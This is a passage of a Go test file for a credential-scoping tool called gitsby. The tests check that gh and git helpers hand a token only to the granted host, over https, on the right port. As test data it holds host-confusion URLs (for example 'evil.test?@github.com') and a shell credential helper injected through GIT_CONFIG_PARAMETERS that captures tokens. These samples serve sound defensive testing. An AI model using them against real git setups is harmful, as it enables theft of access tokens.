	for in, want := range splits {
		if got, ok := ghSplitWords(in); !ok || !slices.Equal(got, want) {
			t.Errorf("ghSplitWords(%q) = %q, %v; want %q", in, got, ok, want)
		}
	}
	for _, in := range []string{`'open`, `"open`, `end\`} {
		if got, ok := ghSplitWords(in); ok {
			t.Errorf("ghSplitWords(%q) = %q, want refused as gh refuses it", in, got)
		}
	}
}

// gh 2.96 files a nested alias under its group, so one set as 'ext zz' runs for each of the group's names, and gets GH_PATH under each as gh runs it. Two names for one alias that say different things run either one as gh picks, so neither gets GH_PATH (2026120510143856).
func TestGhNestedAliasUnderEachGroupName(t *testing.T) { // [dg7hc]
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	t.Setenv("GH_PATH", "")
	testGhGrant(t, "ghe.example.test", "tok_grant")
	aliases := parseGhAliases("ext zz: pr checkout\nskills zs: repo sync\nextensions zl: pr list\next dup: pr checkout\nextension dup: '!echo x'\next same: pr checkout\nextensions  same: pr checkout\n")
	want := map[string]string{"extension zz": "pr checkout", "skill zs": "repo sync", "extension zl": "pr list", "extension dup": "!", "extension same": "pr checkout"}
	if !maps.Equal(aliases, want) {
		t.Errorf("parseGhAliases:\n got %q\nwant %q", aliases, want)
	}
	grantGhAliases(aliases)
	takes := [][]string{{"ext", "zz", "1"}, {"extension", "zz", "1"}, {"extensions", "zz"}, {"-R", "o/r", "extensions", "zz"}, {"skill", "zs"}, {"skills", "zs"}, {"extension", "same"}, {"ext", "same"}}
	for _, args := range takes {
		if !ghMayBeAlias(args) {
			t.Errorf("gh %q: not read as an alias", args)
		}
		if got := envValue(toolEnv("gh", args...), "GH_PATH"); got != self {
			t.Errorf("gh %q: GH_PATH %q, want %q", args, got, self)
		}
	}
	for _, args := range [][]string{{"ext", "zl"}, {"extensions", "zl"}, {"ext", "dup"}, {"extension", "dup"}, {"skills", "zz"}, {"ext", "ls"}, {"skills", "list"}} {
		if got := envValue(toolEnv("gh", args...), "GH_PATH"); got != "" {
			t.Errorf("gh %q: GH_PATH %q, want none", args, got)
		}
	}
}

// gh 2.96 writes an alias double-quoted with yaml.v3's escapes, such as \e, \N and \x80 for U+0080, and runs it as yaml.v3 reads it back, so gitsby reads it the same way. An escape YAML doesn't have counts as a shell alias. The first four lines are what gh printed (2026120510144524).
func TestParseGhAliasesYamlEscapes(t *testing.T) { // [dg7hd]
	list := `esc: "pr checkout --branch \e1"
e2: "version x\a\b\v\f\e\x7F\uFEFF\U0001F600\x9F"
e3: "version x\\y \"q\" \tt"
skills q: "version \x80\N \L \P M \x01"
nul: "pr \0\_\/\	x\ y"
"k\x41y": repo sync
bad: "pr checkout \q"
short: "pr \x4"
sur: "pr \uD800"
big: "pr \U00110000"
end: "pr \"
`
	got := parseGhAliases(list)
	want := map[string]string{
		"esc": "pr checkout --branch \x1b1", "e2": "version x\a\b\v\f\x1b\x7f\ufeff\U0001F600\u009f", "e3": "version x\\y \"q\" \tt", "skill q": "version \u0080\u0085 \u2028 \u2029 M \x01", "nul": "pr \x00\u00a0/\tx y",
		"kAy": "repo sync", "bad": "!", "short": "!", "sur": "!", "big": "!", "end": "!",
	}
	if !maps.Equal(got, want) {
		t.Errorf("parseGhAliases:\n got %q\nwant %q", got, want)
	}
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	t.Setenv("GH_PATH", "")
	testGhGrant(t, "ghe.example.test", "tok_grant")
	grantGhAliases(got)
	if got := envValue(toolEnv("gh", "esc"), "GH_PATH"); got != self {
		t.Errorf("gh esc: GH_PATH %q, want %q", got, self)
	}
	if got := envValue(toolEnv("gh", "bad"), "GH_PATH"); got != "" {
		t.Errorf("gh bad: GH_PATH %q, want none", got)
	}
}

// The API is asked who gh is only over a token variable gh reads for that host. Any other leaves gh's own login in force, which its config gives with no network.
func TestGhActiveLoginAsksOverTheHostsToken(t *testing.T) { // [dh17j]
	logCalls(t, "gh", `case "$1 $2" in "api user") echo from-api ;; "config get") echo from-config ;; esac`)
	vars := []string{"GH_TOKEN", "GITHUB_TOKEN", "GH_ENTERPRISE_TOKEN", "GITHUB_ENTERPRISE_TOKEN"}
	for _, c := range []struct {
		host   string
		reads  []string // the variables gh reads a token for this host from
		others []string
	}{
		{"github.com", vars[:2], vars[2:]},
		{"x.ghe.com", vars[:2], vars[2:]},
		{"ghe.example.test", vars[2:], vars[:2]},
	} {
		ask := func(name, want string) {
			t.Helper()
			for _, v := range vars {
				t.Setenv(v, "")
			}
			if name != "" {
				t.Setenv(name, "tok_fake")
			}
			if got := newApp(newPrinter()).ghActiveLogin(c.host); got != want {
				t.Errorf("%s with %q set: %q, want %q", c.host, name, got, want)
			}
		}
		ask("", "from-config")
		for _, name := range c.reads {
			ask(name, "from-api")
		}
		for _, name := range c.others {
			ask(name, "from-config")
		}
	}
}

// raw gh reads gh's aliases only for a host gh serves, and only for a command word that isn't one of gh's own, so 'raw gh pr list' and 'raw gh api' cost no extra start of gh.
func TestGhAliasesReadOnlyWhenOneMayRun(t *testing.T) { // [dg7gm]
	logFile := logCalls(t, "gh", `[ "$1 $2" = "alias list" ] && echo 'co: pr checkout'`)
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	for _, v := range []string{"GH_PATH", "GH_HOST", "GH_REPO"} {
		t.Setenv(v, "")
	}
	t.Setenv("GH_PROMPT_DISABLED", "1")
	// grant is what selectAccount does once it has a token for a host gh serves.
	grant := func(args ...string) (int, string) {
		t.Helper()
		if err := os.WriteFile(logFile, nil, 0o600); err != nil {
			t.Fatal(err)
		}
		const host = "ghe.example.test"
		testGrant(t, host, "tok_grant")
		a := newApp(newPrinter())
		a.acct.credHost, a.acct.ghArgs = host, args
		a.ghMayHold(host)
		if a.acct.ghToken {
			grantGh(host, "tok_grant")
			if a.acct.ghAliases != nil {
				grantGhAliases(a.acct.ghAliases)
			}
		}
		return callsTo(t, logFile, "alias list"), envValue(toolEnv("gh", args...), "GH_PATH")
	}
	for _, args := range [][]string{{"pr", "list"}, {"api", "user"}, {"repo", "sync"}, {"--version"}, {}, {"run", "ls"}, {"ext", "ls"}} {
		if n, _ := grant(args...); n != 0 {
			t.Errorf("gh %q read the aliases %d times, want none", args, n)
		}
	}
	for _, args := range [][]string{{"co", "1"}, {"pr", "c"}, {"my-ext"}, {"run", "x"}} {
		n, ghPath := grant(args...)
		if n != 1 {
			t.Errorf("gh %q read the aliases %d times, want once", args, n)
		}
		if want := map[bool]string{true: self}[args[0] == "co"]; ghPath != want {
			t.Errorf("gh %q: GH_PATH %q, want %q", args, ghPath, want)
		}
	}
}

// Under a Gitea account gh holds no token, so raw gh never reads its aliases, and an alias gets no GH_PATH.
func TestGhAliasesNotReadUnderAGiteaAccount(t *testing.T) { // [dh17k]
	logFile := logCalls(t, "gh", `[ "$1 $2" = "alias list" ] && echo 'co: pr checkout'`)
	for _, v := range []string{"GH_PATH", "GH_HOST", "GH_REPO", "GIT_CONFIG_PARAMETERS", userEnvVar} {
		t.Setenv(v, "")
	}
	// selectAccount sets these for the process, so t.Setenv is here to put them back.
	t.Setenv("GIT_CONFIG_COUNT", "0")
	for _, n := range []string{"0", "1"} {
		t.Setenv("GIT_CONFIG_KEY_"+n, "")
		t.Setenv("GIT_CONFIG_VALUE_"+n, "")
	}
	t.Setenv("GITSBY_ACCOUNT", "work")
	t.Cleanup(func() { setGrant("", "") })
	t.Chdir(t.TempDir())
	tokenFile := filepath.Join(t.TempDir(), "gitea.token")
	if err := os.WriteFile(tokenFile, []byte("tok_gt\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	a := newApp(newPrinter())
	loadConfigFile(t, a.cfg, &a.opt, "account: work\n\thost: gitea.example.test\n\tuser: bob\n\ttokenfile: "+filepath.ToSlash(tokenFile)+"\n")
	a.acct.ghArgs = []string{"co", "1"}
	if err := a.resolveAccount(a.contextDir(), ""); err != nil {
		t.Fatal(err)
	}
	if err := a.selectAccount(true); err != nil {
		t.Fatal(err)
	}
	if host, token := granted(); host != "gitea.example.test" || token != "tok_gt" {
		t.Fatalf("the run holds %q for %q, want the Gitea account's token", token, host)
	}
	if got := envValue(toolEnv("gh", "co", "1"), "GH_PATH"); got != "" {
		t.Errorf("gh co 1: GH_PATH %q, want none", got)
	}
	if n := callsTo(t, logFile, "alias list"); n != 0 {
		t.Errorf("gh co 1 read the aliases %d times, want none", n)
	}
}

// gh 2.96's fetch, pull and push pass its helper with no host, read after every clear gitsby gives, and gh answers it for any host with GH_ENTERPRISE_TOKEN (2026120317325583). With the GH_PATH gitsby gives, that helper is gitsby, which answers only the grant's host. The pairs are the ones gh's AuthenticatedCommand builds, run through real git.
func TestGhFetchHelperAnswersOnlyTheGrantHost(t *testing.T) { // [dg6n7]
	credFixture(t)
	grantFor("gh", "GH_ENTERPRISE_TOKEN=tok_grant")
	t.Setenv("GH_PATH", "")
	env := toolEnv("gh", "repo", "sync")
	ghPath := envValue(env, "GH_PATH")
	if ghPath == "" {
		t.Fatal("gh repo sync got no GH_PATH")
	}
	ghPairs := []string{"credential.helper=", fmt.Sprintf("credential.helper=!%q auth git-credential", ghPath)}
	for _, host := range []string{"other.example.test", "OTHER.example.test", "caller.example.test", "ghe.example.test.evil.test"} {
		if got := credFill(t, env, host, ghPairs...); got != "" {
			t.Errorf("gh's fetch helper, asked for %s: %s", host, got)
		}
	}
	for _, host := range []string{"ghe.example.test", "GHE.example.test"} {
		if got := credFill(t, env, host, ghPairs...); got != "password=tok_grant" {
			t.Errorf("gh's fetch helper, asked for the grant's host %s: %q, want the grant's token", host, got)
		}
	}
}

// ghCredential takes only gh's helper call, and only when GH_PATH names this binary, which a gitsby run sets for gh alone. gitsby has no auth command, so the call can't be one of its own.
func TestGhCredentialTakesOnlyItsCall(t *testing.T) { // [dg6n8]
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	t.Setenv(grantHostVar, "ghe.example.test")
	t.Setenv(hostTokenVar, "tok_grant")
	t.Setenv(userEnvVar, "acct")
	ask := func(argv ...string) (bool, string) {
		var out strings.Builder
		took := ghCredential(argv, strings.NewReader("protocol=https\nhost=GHE.example.test\nusername=acct\npassword=tok_grant\n\n"), &out)
		return took, out.String()
	}
	t.Setenv("GH_PATH", self)
	if took, out := ask("auth", "git-credential", "get"); !took || out != "username=acct\npassword=tok_grant\n" {
		t.Errorf("get for the grant's host: %v %q", took, out)
	}
	for _, op := range []string{"store", "erase", "bogus"} {
		if took, out := ask("auth", "git-credential", op); !took || out != "" {
			t.Errorf("%s: %v %q, want taken and nothing written", op, took, out)
		}
	}
	for _, argv := range [][]string{{"auth", "git-credential"}, {"auth", "token"}, {"auth", "git-credential", "get", "x"}, {"git-credential", "get"}} {
		if took, _ := ask(argv...); took {
			t.Errorf("%v taken", argv)
		}
	}
	other := filepath.Join(t.TempDir(), "gh")
	if err := os.WriteFile(other, []byte("#!/bin/sh\n"), 0o700); err != nil {
		t.Fatal(err)
	}
	for _, ghPath := range []string{"", other, "gh"} {
		t.Setenv("GH_PATH", ghPath)
		if took, _ := ask("auth", "git-credential", "get"); took {
			t.Errorf("taken with GH_PATH %q", ghPath)
		}
	}
}

// gh's fetch helper has no host or scheme in its key, so git asks it for an http:// remote too, and the grant's token went out in cleartext. gh's own helper answers only https, as gitsby's own helper does through its key (2026120419500452).
func TestGhCredentialOnlyHTTPS(t *testing.T) { // [dg6p9]
	credFixture(t)
	grantFor("gh", "GH_ENTERPRISE_TOKEN=tok_grant")
	t.Setenv("GH_PATH", "")
	env := toolEnv("gh", "repo", "sync")
	ghPairs := []string{"credential.helper=", fmt.Sprintf("credential.helper=!%q auth git-credential", envValue(env, "GH_PATH"))}
	for _, protocol := range []string{"http", "HTTPS", "ssh", "https "} {
		if got := credFillAs(t, env, protocol, "ghe.example.test", ghPairs...); got != "" {
			t.Errorf("gh's fetch helper, asked for the grant's host over %q: %s", protocol, got)
		}
	}
	if got := credFillAs(t, env, "https", "ghe.example.test", ghPairs...); got != "password=tok_grant" {
		t.Errorf("gh's fetch helper, asked for the grant's host over https: %q, want the grant's token", got)
	}
	// git always sends a protocol. One that's missing, or comes after the host, is read the same way gh reads it.
	t.Setenv("GH_PATH", envValue(env, "GH_PATH"))
	t.Setenv(grantHostVar, "ghe.example.test")
	t.Setenv(hostTokenVar, "tok_grant")
	for _, req := range []string{"host=ghe.example.test\n\n", "protocol=http\nhost=ghe.example.test\n\n", "host=ghe.example.test\nprotocol=http\n\n", "protocol=https\nprotocol=http\nhost=ghe.example.test\n\n"} {
		var out strings.Builder
		if took := ghCredential([]string{"auth", "git-credential", "get"}, strings.NewReader(req), &out); !took || out.String() != "" {
			t.Errorf("%q: %v %q, want taken and nothing written", req, took, out.String())
		}
	}
	var out strings.Builder
	if ghCredential([]string{"auth", "git-credential", "get"}, strings.NewReader("host=ghe.example.test\nprotocol=https\n\n"), &out); out.String() == "" {
		t.Error("https after the host: nothing written")
	}
}

// gh 2.96 starts GH_PATH as 'send-telemetry' at exit, payload on stdin, while telemetry is on. Under the GH_PATH gitsby gives, it goes on to the real gh, as under plain gh (2026120317325583).
func TestGhTelemetryGoesToGh(t *testing.T) { // [dg6n9]
	if runtime.GOOS == "windows" {
		t.Skip("the fake gh is a shell script")
	}
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	got := filepath.Join(dir, "got")
	if err := os.WriteFile(filepath.Join(dir, "gh"), []byte("#!/bin/sh\n{ echo \"$*\"; /bin/cat; } > '"+got+"'\nexit 3\n"), 0o700); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", dir)
	t.Setenv("GH_PATH", "")
	if _, took := ghTelemetry([]string{"send-telemetry"}, strings.NewReader("{}")); took {
		t.Error("taken with no GH_PATH")
	}
	t.Setenv("GH_PATH", self)
	if _, took := ghTelemetry([]string{"send-telemetry", "x"}, strings.NewReader("{}")); took {
		t.Error("send-telemetry x taken")
	}
	code, took := ghTelemetry([]string{"send-telemetry"}, strings.NewReader(`{"events":[]}`))
	if !took || code != 3 {
		t.Errorf("send-telemetry: took %v, exit %d, want gh's 3", took, code)
	}
	if b, _ := os.ReadFile(got); string(b) != "send-telemetry\n{\"events\":[]}" {
		t.Errorf("gh got %q", b)
	}
}

// A gitsby run started under another one inherits the outer run's helper line and token, and its own grant for another host gave the outer host its token (2026120313535864). The helper answers only for the host that comes with the token.
func TestNestedRunHelperKeepsItsHost(t *testing.T) { // [dg4zt]
	credFixture(t)
	t.Setenv("GIT_CONFIG_KEY_3", helperKey("outer.example.test"))
	t.Setenv("GIT_CONFIG_VALUE_3", grantHelper)
	t.Setenv("GIT_CONFIG_COUNT", "4")
	t.Setenv(hostTokenVar, "tok_outer")
	t.Setenv(grantHostVar, "outer.example.test")
	for _, tool := range []string{"git", "gh", "glab"} {
		if got := credFill(t, toolEnv(tool), "outer.example.test"); got != "" {
			t.Errorf("%s in the inner run, asked for the outer run's host: %s", tool, got)
		}
		if got := credFill(t, toolEnv(tool), "GHE.example.test"); got != "password=tok_grant" {
			t.Errorf("%s in the inner run, asked for its own host: %q", tool, got)
		}
	}
	setGrant("", "")
	if got := credFill(t, os.Environ(), "outer.example.test"); got != "password=tok_outer" {
		t.Errorf("with no grant of its own, the outer run's helper gave %q, want the outer token", got)
	}
}

// An https remote that names port 443, or a bare ':', matches a helper key with no port, and git sends the port in the host it asks about. Both helpers and gh's fetch helper answered nothing for it (2026120718074406). Any other port is another server.
func TestHelpersTakeHTTPSPort(t *testing.T) { // [dgb0w]
	credFixture(t)
	for _, host := range []string{"ghe.example.test:443", "GHE.example.test:443", "ghe.example.test:"} {
		if got := credFill(t, toolEnv("git"), host); got != "password=tok_grant" {
			t.Errorf("gitsby's helper, asked for %s: %q, want the grant's token", host, got)
		}
	}
	sh, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("no sh")
	}
	// git asks a helper only for a port its key matches, so the helper is run by hand for the rest.
	ask := func(helper, host string, env ...string) bool {
		cmd := exec.Command(sh, "-c", strings.TrimPrefix(helper, "!")+` "$@"`, "helper", "get")
		cmd.Env = append(os.Environ(), env...)
		cmd.Stdin = strings.NewReader("protocol=https\nhost=" + host + "\n\n")
		out, err := cmd.Output()
		if err != nil {
			t.Fatalf("%s: %v", host, err)
		}
		return strings.Contains(string(out), "password=tok_")
	}
	fakeTool(t, "git", `case "$*" in
"config --global --includes --get gitsby.host") echo ghe.example.test ;;
"config --global --includes --get gitsby.ghTokenFile") echo "$FAKE_TOKEN_FILE" ;;
esac`)
	file := filepath.ToSlash(filepath.Join(t.TempDir(), "tok"))
	if err := os.WriteFile(file, []byte("tok_file\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	t.Setenv(hostTokenVar, "tok_grant")
	t.Setenv(grantHostVar, "ghe.example.test")
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	t.Setenv("GH_PATH", self)
	gh := func(host string) bool {
		var out strings.Builder
		ghCredential([]string{"auth", "git-credential", "get"}, strings.NewReader("protocol=https\nhost="+host+"\n\n"), &out)
		return out.String() != ""
	}
	for host, want := range map[string]bool{"ghe.example.test:443": true, "ghe.example.test:": true, "ghe.example.test:8443": false, "ghe.example.test:4430": false, "ghe.example.test:1443": false, "ghe.example.test:443x": false, "other.test:443": false, ":443": false} {
		if got := ask(grantHelper, host); got != want {
			t.Errorf("gitsby's helper, asked for %s: gave %v, want %v", host, got, want)
		}
		if got := ask(fragmentHelper(false), host, "FAKE_TOKEN_FILE="+file); got != want {
			t.Errorf("the fragment helper, asked for %s: gave %v, want %v", host, got, want)
		}
		if got := gh(host); got != want {
			t.Errorf("gh's fetch helper, asked for %s: gave %v, want %v", host, got, want)
		}
		if got := sameService(host, "ghe.example.test"); got != want {
			t.Errorf("sameService(%s): %v, want %v", host, got, want)
		}
	}
}

// gitTokenGap says git gets no token for exactly the remotes real git asks no helper about, so whoami can't say the account applies to git where it doesn't. An https origin on port 3000 got nothing while whoami said the account applied (2026120721522000).
func TestGitTokenGapMatchesGit(t *testing.T) { // [dgc1y]
	credFixture(t)
	for _, url := range []string{
		"https://ghe.example.test/acme/proj.git", "https://ghe.example.test:443/acme/proj.git", "https://ghe.example.test:/acme/proj.git",
		"https://bob@ghe.example.test:443/acme/proj.git", "https://ghe.example.test:3000/acme/proj.git", "https://ghe.example.test:3000",
		"https://ghe.example.test:0443/acme/proj.git", "https://bob:pw@ghe.example.test:8443/acme/proj.git", "http://ghe.example.test/acme/proj.git",
		"http://ghe.example.test:443/acme/proj.git",
	} {
		cmd := toolCmd("git", "credential", "fill")
		cmd.Env = append(toolEnv("git"), "GIT_TERMINAL_PROMPT=0", "GIT_ASKPASS=", "SSH_ASKPASS=")
		cmd.Stdin = strings.NewReader("url=" + url + "\n\n")
		out, err := cmd.Output()
		var exit *exec.ExitError
		if err != nil && !errors.As(err, &exit) {
			t.Fatalf("git credential fill didn't run: %v", err)
		}
		gotToken := strings.Contains(string(out), "password=tok_grant")
		if gap := gitTokenGap(url); gotToken != (gap == "") {
			t.Errorf("%s: git got the token %v, but gitTokenGap says %q", url, gotToken, gap)
		}
	}
	for url, want := range map[string]string{
		"git@ghe.example.test:acme/proj.git": "", "ssh://git@ghe.example.test:2222/acme/proj.git": "", "": "", "/srv/proj.git": "",
		"https://[::1]:3000/acme/proj.git": "port 3000", "https://[::1]/acme/proj.git": "", "https://ghe.example.test:3000?x=@y:443": "port 3000",
		"https://ghe.example.test:3000/acme/proj.git": "port 3000", "http://ghe.example.test/acme/proj.git": "plain http",
		// Userinfo with a password and no port: dropping it would read 'pw@ghe.example.test' as a port. Not in the git loop above, since git never asks a helper when the URL carries the password.
		"https://bob:pw@ghe.example.test/acme/proj.git": "", "https://bob:pw@ghe.example.test:3000/acme/proj.git": "port 3000",
	} {
		got := gitTokenGap(url)
		if (want == "") != (got == "") || !strings.Contains(got, want) {
			t.Errorf("gitTokenGap(%q) = %q, want one naming %q", url, got, want)
		}
	}
}

// paramsFromGit is GIT_CONFIG_PARAMETERS as real git writes it for these -c pairs, as a git alias or hook above gitsby would leave it.
func paramsFromGit(t *testing.T, pairs ...string) string {
	t.Helper()
	args := []string{"-c", "alias.penv=!printenv GIT_CONFIG_PARAMETERS"}
	for _, p := range pairs {
		args = append(args, "-c", p)
	}
	out, err := toolCmd("git", append(args, "penv")...).Output()
	if err != nil {
		t.Fatalf("git alias didn't run: %v", err)
	}
	return strings.TrimSuffix(string(out), "\n")
}

// credApprove runs real git credential approve for host in env, as git does after a login works, so every helper in the list is asked to store it.
func credApprove(t *testing.T, env []string, host, password string) {
	t.Helper()
	cmd := toolCmd("git", "credential", "approve")
	cmd.Env = append(env, "GIT_TERMINAL_PROMPT=0")
	cmd.Stdin = strings.NewReader("protocol=https\nhost=" + host + "\nusername=acct\npassword=" + password + "\n\n")
	if err := cmd.Run(); err != nil {
		t.Fatalf("git credential approve: %v", err)
	}
}

// A git above gitsby that was given -c credential.helper, such as one running an alias or a hook, leaves it in GIT_CONFIG_PARAMETERS. git reads that after every GIT_CONFIG_COUNT key, so the helper outlasted both clears: it answered any host for a git gh, glab or tea starts, and was asked to store the grant's token (2026120317325559).
func TestCallerParamsHelperCleared(t *testing.T) { // [dg69z]
	credFixture(t)
	stored := filepath.Join(t.TempDir(), "stored")
	// A quote and a '!' in the value, which git closes out of the quoting.
	// A key with no value, which git writes with no '=', ahead of the helper.
	params := paramsFromGit(t, "advice.detachedHead", "core.abbrev=12", `credential.helper=!f(){ case $1 in get) echo username=u; echo password=tok_params ;; store) cat >> "`+stored+`" ;; esac; echo "'" > /dev/null; }; f`)
	t.Setenv("GIT_CONFIG_PARAMETERS", params)
	for _, k := range []string{"GIT_CONFIG_KEY_3", "GIT_CONFIG_VALUE_3", "GIT_CONFIG_KEY_4", "GIT_CONFIG_VALUE_4"} {
		t.Setenv(k, "")
	}
	if err := setGrantHelper("ghe.example.test"); err != nil {
		t.Fatal(err)
	}
	if !strings.HasPrefix(os.Getenv("GIT_CONFIG_PARAMETERS"), params+" ") {
		t.Errorf("the caller's -c pairs weren't kept first: %q", os.Getenv("GIT_CONFIG_PARAMETERS"))
	}
	ghOwn := []string{helperKey("ghe.example.test") + "=", helperKey("ghe.example.test") + "=!f(){ echo username=u; echo password=tok_ghown; }; f"}
	for _, tool := range []string{"gh", "glab", "tea"} {
		env := toolEnv(tool)
		if got := credFill(t, env, "third.example.test"); got != "" {
			t.Errorf("a git %s starts, asked for another host: %s", tool, got)
		}
		if got := credFill(t, env, "ghe.example.test"); got != "password=tok_grant" {
			t.Errorf("a git %s starts, asked for the grant's host: %q", tool, got)
		}
		if got := credFill(t, env, "ghe.example.test", ghOwn...); got != "password=tok_ghown" {
			t.Errorf("a git %s starts with its own -c helper: %q, want that helper's", tool, got)
		}
		credApprove(t, env, "ghe.example.test", "tok_grant")
	}
	for _, tool := range []string{"git", "tig", "lazygit"} {
		env := toolEnv(tool)
		if got := credFill(t, env, "third.example.test"); got != "password=tok_params" {
			t.Errorf("%s asked for another host: %q, want the caller's -c helper", tool, got)
		}
		if got := credFill(t, env, "ghe.example.test"); got != "password=tok_grant" {
			t.Errorf("%s asked for the grant's host: %q", tool, got)
		}
		credApprove(t, env, "ghe.example.test", "tok_grant")
	}
	if b, err := os.ReadFile(stored); err == nil {
		t.Errorf("the caller's -c helper was asked to store the grant's token: %q", b)
	}
	// Both quoting forms read back through real git: a key holding '=' takes the newer one.
	odd := "credential.https://a=b.example.test.helper"
	t.Setenv("GIT_CONFIG_PARAMETERS", configParamsAfter(odd, `x'!y`, "core.abbrev", `9'!`))
	for key, want := range map[string]string{odd: `x'!y`, "core.abbrev": `9'!`} {
		if got, err := toolCmd("git", "config", "--get", key).Output(); err != nil || strings.TrimSpace(string(got)) != want {
			t.Errorf("git read %s back as %q (%v), want %q", key, got, err, want)
		}
	}
}

// A build from before 2026120313535864 sets GITSBY_HOST_TOKEN with no host beside it. Nested under this run, it left this run's host check standing and swapped the token under it. Above this run, its helper line read this run's token (2026120317325610).
func TestOlderBuildNestedKeepsTokens(t *testing.T) { // [dg6a0]
	credFixture(t)
	// v3.0.0-beta.1's helper, as it put it under its host's key.
	older := `!f(){ test "$1" = get && { echo "username=${GITSBY_HOST_USER}"; echo "password=${GITSBY_HOST_TOKEN}"; }; }; f`
	inner := append(toolEnv("git"), "GITSBY_HOST_TOKEN=tok_older",
		"GIT_CONFIG_KEY_3="+helperKey("older.example.test"), "GIT_CONFIG_VALUE_3=",
		"GIT_CONFIG_KEY_4="+helperKey("older.example.test"), "GIT_CONFIG_VALUE_4="+older, "GIT_CONFIG_COUNT=5")
	if got := credFill(t, inner, "ghe.example.test"); got != "password=tok_grant" {
		t.Errorf("an older build nested in this run, asked for this run's host: %q, want this run's token", got)
	}
	if got := credFill(t, inner, "older.example.test"); got != "password=tok_older" {
		t.Errorf("an older build nested in this run, asked for its own host: %q", got)
	}
	t.Setenv("GITSBY_HOST_TOKEN", "tok_outer")
	t.Setenv("GIT_CONFIG_KEY_0", helperKey("outer.example.test"))
	t.Setenv("GIT_CONFIG_VALUE_0", older)
	// gh's and glab's gits get no helper but gitsby's, so nothing there.
	for _, tool := range []string{"git", "gh", "glab"} {
		if got := credFill(t, toolEnv(tool), "outer.example.test"); got == "password=tok_grant" || (tool == "git" && got != "password=tok_outer") {
			t.Errorf("%s under an older build's run, asked for that run's host: %q, want its own token", tool, got)
		}
	}
}

// The host ends at the first '/', '?' or '#', as net/url and git read it, so a '?@' or '#@' can't put the account's host where the token check reads it (2026112017135807). An ssh:// host ends only at '/', as git's connect.c reads it, so there the '?@' names the host git's ssh connects to (2026120414055627).
func TestSplitRemoteURLHostEnds(t *testing.T) { // [dfjxd]
	for _, c := range []struct{ in, host, path string }{
		{"http://127.0.0.1:8080?@ghe.example.test/x", "127.0.0.1", ""},
		{"http://127.0.0.1:8080#@ghe.example.test/x", "127.0.0.1", ""},
		{"https://evil.test?@github.com/acme/proj.git", "evil.test", ""},
		{"https://evil.test/?@github.com/acme/proj.git", "evil.test", ""},
		{"https://user@github.com/acme/proj.git", "github.com", "acme/proj.git"},
		{"https://a@b@github.com/acme/proj", "github.com", "acme/proj"},
		{"https://github.com/acme/proj.git?x=1#y", "github.com", "acme/proj.git"},
		{"ssh://git@[::1]:22/acme/proj.git", "::1", "acme/proj.git"},
		{"ssh://git@host.test:owner/proj.git", "host.test", "proj.git"},
		{"ssh://git@host.test?@github.com/acme/proj.git", "github.com", "acme/proj.git"},
		{"ssh://git@host.test#@github.com/acme/proj.git", "github.com", "acme/proj.git"},
		{"git+ssh://git@host.test?@github.com/acme/proj.git", "github.com", "acme/proj.git"},
		{"ssh+git://git@host.test:2222/acme/proj.git", "host.test", "acme/proj.git"},
		{"git@github.com:acme/proj.git", "github.com", "acme/proj.git"},
	} {
		if host, path, _ := splitRemoteURL(c.in); host != c.host || path != c.path {
			t.Errorf("%q -> %q %q, want %q %q", c.in, host, path, c.host, c.path)
		}
	}
	a := newApp(newPrinter())
	a.acct.credHost = "ghe.example.test"
	for _, arg := range []string{"http://127.0.0.1:9?@ghe.example.test/x", "http://127.0.0.1:9#@ghe.example.test/x"} {
		// The server is named with its scheme and port since 2026120818224952, which marks plain http as never the token's host.
		if x := a.tokenElsewhere(ghNamedHosts([]string{"api", arg})); x != "http://127.0.0.1:9" {
			t.Errorf("gh api %q: elsewhere %q, want http://127.0.0.1:9", arg, x)
		}
		if x := a.tokenElsewhere(glabNamedHosts([]string{"api", arg})); x != "http://127.0.0.1:9" {
			t.Errorf("glab api %q: elsewhere %q, want http://127.0.0.1:9", arg, x)
		}
	}
}

// An account whose host was ignored names no host its token is for, so it gets no
// token and no helper anywhere, rather than github.com's (2026112017135838).
func TestIgnoredHostBanksNowhere(t *testing.T) { // [dfjxe]
	file := filepath.ToSlash(filepath.Join(t.TempDir(), "gt.tok"))
	for _, host := range []string{"https://gitea.example.test", "gitea.example.test:3000"} {
		a := newApp(newPrinter())
		a.cfg = writeConfig(t, "account: bad\n\thost: "+host+"\n\tuser: gtuser\n\ttokenfile: "+file+"\n\naccount: good\n\ttokenfile: "+file+"\n")
		if got := a.cfg.hostOf("bad"); got != "" {
			t.Errorf("%s: hostOf = %q, want nothing", host, got)
		}
		if got := a.cfg.hostOf("good"); got != "github.com" {
			t.Errorf("%s: an account with no host is %q, want github.com", host, got)
		}
		a.acct.name = "bad"
		if a.accountServesHost("github.com") {
			t.Errorf("%s: the account serves github.com", host)
		}
		for _, k := range a.fragmentKeys("bad") {
			if k.value != "" && (strings.HasPrefix(k.key, "credential.") || strings.HasPrefix(k.key, "gitsby.")) {
				t.Errorf("%s: the fragment sets %s = %q", host, k.key, k.value)
			}
		}
	}
}

// gh answers 'auth token --user' for GH_HOST's host when none is named, so a
// github.com account took the token gh holds for the same login on Enterprise
// (2026112017135855).
func TestGhTokenAskedForItsHost(t *testing.T) { // [dfjxf]
	fakeTool(t, "gh", `echo "$*"`)
	if got := probeGhToken("github.com", "jim"); got != "auth token --user jim --hostname github.com" {
		t.Errorf("asked %q", got)
	}
	if got := probeGhToken("", "jim"); got != "" {
		t.Errorf("asked with no host: %q", got)
	}
	if !strings.Contains(fragmentHelper(true), `gh auth token --user "$u" --hostname "$h"`) {
		t.Error("the fragment helper asks gh with no host")
	}
}

// gh takes a repo where ghRepoPlaces says, and reads a host there whether or not it has a dot. Each row is walked: a bare repo, each repo flag in both spellings, a colon where repo clone reads one, and in a row that takes only the first word, every value flag ahead of the repo and a second word after it, which isn't read (2026120818224971).
func TestGhReposWhereGhTakesThem(t *testing.T) { // [dgc83]
	named := func(args ...string) bool { return slices.Contains(ghNamedHosts(args), "intranet") }
	for key, place := range ghRepoPlaces {
		cmd := strings.Fields(key)
